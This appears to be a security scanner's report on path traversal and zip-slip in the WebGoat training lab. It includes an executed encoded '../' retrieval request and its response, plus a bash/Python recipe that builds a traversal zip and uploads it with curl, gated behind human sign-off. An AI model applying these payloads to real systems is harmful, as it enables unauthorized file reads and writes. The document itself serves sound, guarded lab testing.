MANUAL VERIFICATION REQUIRED — DO NOT AUTO-RUN

# Path traversal / zip-slip — WebGoat PathTraversal lesson

Classification: **manual** (file upload and archive extraction can write
outside the intended directory, so it is not an automatic probe). Only the
lesson surface was read (`path-traversal-surface`).

## Read-only retrieval (executed and confirmed)

The retrieval endpoint is separately vulnerable and was tested with a GET only:

```http
GET /WebGoat/PathTraversal/random-picture?id=%2e%2e%2f%2e%2e%2fpath-traversal-secret HTTP/1.1
Host: 127.0.0.1:8080
Cookie: <redacted>

HTTP/1.1 200
Content-Type: image/jpeg
Content-Length: 63

You found it submit the SHA-512 hash of your username as answer
```

The raw `..`/`/` form is rejected with 400; the fully encoded `%2e%2e%2f` form
passes the filter and is decoded before the file path is built. The control
`id=udjat-control-<random>.txt` was 404 and did not contain the marker. This is
the unique path-traversal confirmation in `checks-2026-11-14.json`; the upload
and zip-slip instructions below remain **manual-only**.

## Exact request for the operator

Use a disposable lab copy and a harmless text canary, never a real file.

```bash
# 1. Create a tiny canary and an archive with a traversal entry.
printf 'udjat-path-canary\n' > /tmp/udjat-canary.txt
python3 - <<'PY'
import zipfile
with zipfile.ZipFile('/tmp/udjat-path.zip', 'w') as z:
    z.writestr('../../udjat-canary.txt', 'udjat-path-canary\n')
PY

# 2. Submit it to the lesson upload form only after operator approval.
curl -sS -i \
  -H "Cookie: $WG_COOKIE" \
  -F 'uploadedFile=@/tmp/udjat-path.zip;type=application/zip' \
  -F 'fullName=Udjat Canary' \
  -F 'email=udjat@example.invalid' \
  -F 'password=disposable-only' \
  'http://127.0.0.1:8080/WebGoat/PathTraversal/zip-slip'
```

Expected if weak: the archive extracts a canary outside the intended upload
directory, or the lesson reports a traversal/zip-slip success. Check the lab
filesystem for the canary and remove it afterward.

False-positive distinction: a successful upload inside the intended directory
is not traversal. The canary must appear at a path outside that directory, and
the response must not simply echo the filename.

## Limits and warnings

- This writes a file; use a disposable lab snapshot and clean up.
- Do not upload a real archive, executable, symlink or large file.
- Do not use `../` against production or a shared host.
- One canary only; do not chain to code execution.

## Human sign-off checklist

- [ ] I approve a single harmless file-write test.
- [ ] I have a snapshot/backup and a cleanup command.
- [ ] I captured the raw upload response and the canary path.
- [ ] I removed the canary and verified the lab is unchanged.
- [ ] I did not upload a real or executable file.
